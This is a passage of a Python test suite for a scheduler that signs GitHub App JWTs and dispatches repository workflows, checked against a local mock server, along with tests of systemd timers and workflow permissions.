            self.assertTrue((service.with_suffix('.timer')).exists(), service.name)
            self.assertIn('User=lumina-scheduler', service.read_text())

    def test_install_enables_every_timer(self):
        install = (self.here / 'install.sh').read_text()
        for timer in (self.here / 'systemd').glob('*.timer'):
            self.assertIn(timer.name, install)

    def test_dispatch_signs_a_jwt_and_dispatches_with_a_scoped_token(self):
        import base64
        import http.server
        import threading

        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp)
        key, pub = tmp / 'app.pem', tmp / 'app.pub'
        subprocess.run(['openssl', 'genrsa', '-out', str(key), '2048'], check=True, capture_output=True)
        subprocess.run(['openssl', 'rsa', '-in', str(key), '-pubout', '-out', str(pub)], check=True, capture_output=True)
        config = tmp / 'config.env'
        config.write_text(f'APP_CLIENT_ID=Iv1.test\nAPP_KEY_FILE={key}\n')
        requests = []

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def _reply(self, status, body):
                data = json.dumps(body).encode()
                self.send_response(status)
                self.send_header('Content-Type', 'application/json')
                self.send_header('Content-Length', str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def do_GET(self):
                requests.append(('GET', self.path, self.headers['Authorization'], None))
                self._reply(200, {'id': 42})

            def do_POST(self):
                length = int(self.headers.get('Content-Length') or 0)
                body = json.loads(self.rfile.read(length) or b'{}')
                requests.append(('POST', self.path, self.headers['Authorization'], body))
                if self.path.endswith('/access_tokens'):
                    self._reply(201, {'token': 'ghs_secret'})
                else:
                    self.send_response(204)
                    self.end_headers()

        server = http.server.HTTPServer(('127.0.0.1', 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        env = dict(os.environ, LUMINA_SCHEDULER_CONFIG=str(config),
                   GITHUB_API_URL=f'http://127.0.0.1:{server.server_port}')
        result = subprocess.run(['bash', str(self.here / 'dispatch.sh'), 'repo-sync.yml', 'dry_run=true'],
                                env=env, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn('ghs_secret', result.stdout + result.stderr)

        get, tokens, dispatch = requests
        self.assertEqual(get[1], '/repos/lumina-w/engineering-standards/installation')
        jwt = get[2].split()[1]
        header, payload, signature = jwt.split('.')
        pad = lambda s: base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))
        claims = json.loads(pad(payload))
        self.assertEqual(claims['iss'], 'Iv1.test')
        self.assertLessEqual(claims['exp'] - claims['iat'], 600)
        (tmp / 'signed').write_bytes(f'{header}.{payload}'.encode())
        (tmp / 'sig').write_bytes(pad(signature))
        verify = subprocess.run(['openssl', 'dgst', '-sha256', '-verify', str(pub), '-signature',
                                 str(tmp / 'sig'), str(tmp / 'signed')], capture_output=True, text=True)
        self.assertIn('Verified OK', verify.stdout)

        self.assertEqual(tokens[1], '/app/installations/42/access_tokens')
        self.assertEqual(tokens[3], {'repositories': ['engineering-standards'], 'permissions': {'actions': 'write'}})
        self.assertEqual(dispatch[1], '/repos/lumina-w/engineering-standards/actions/workflows/repo-sync.yml/dispatches')
        self.assertEqual(dispatch[2], 'Bearer ghs_secret')
        self.assertEqual(dispatch[3], {'ref': 'main', 'inputs': {'dry_run': 'true'}})

    def test_dispatch_rejects_a_bad_workflow_name(self):
        result = subprocess.run(['bash', str(self.here / 'dispatch.sh'), 'sub/x.yml'],
                                env=dict(os.environ, LUMINA_SCHEDULER_CONFIG='/dev/null', APP_CLIENT_ID='x'),
                                capture_output=True, text=True)
        self.assertNotEqual(result.returncode, 0)

    def test_dispatched_full_dry_run_updates_the_drift_issue(self):
        sync = yaml.safe_load((self.root / '.github/workflows/repo-sync.yml').read_text())
        step = next(s for s in sync['jobs']['sync']['steps'] if s.get('name') == 'Update the drift issue')
        self.assertIn("github.event_name == 'workflow_dispatch' && inputs.dry_run && inputs.repos == '' && inputs.scope == 'all'", step['if'])
        self.assertIn('merge-release-upgrades.yml', step['run'])
        self.assertEqual(sync['permissions'].get('actions'), 'read')

    def test_merge_release_upgrades_watches_repo_sync(self):
        merge = yaml.safe_load((self.root / '.github/workflows/merge-release-upgrades.yml').read_text())
        watch = merge['jobs']['watch-repo-sync']
        self.assertEqual(watch['permissions'], {'actions': 'read'})
        self.assertIn('repo-sync.yml', watch['steps'][0]['run'])
        self.assertIn('exit 1', watch['steps'][0]['run'])

    def test_repo_sync_sets_a_website_only_when_it_responds(self):
        text = (self.root / '.github/workflows/repo-sync.yml').read_text()
        self.assertIn('website_responds(wanted["homepage"])', text)
        self.assertIn('website_status[url] = e.code < 500', text)
        self.assertIn('"(website)"', text)


if __name__ == '__main__':
    unittest.main()
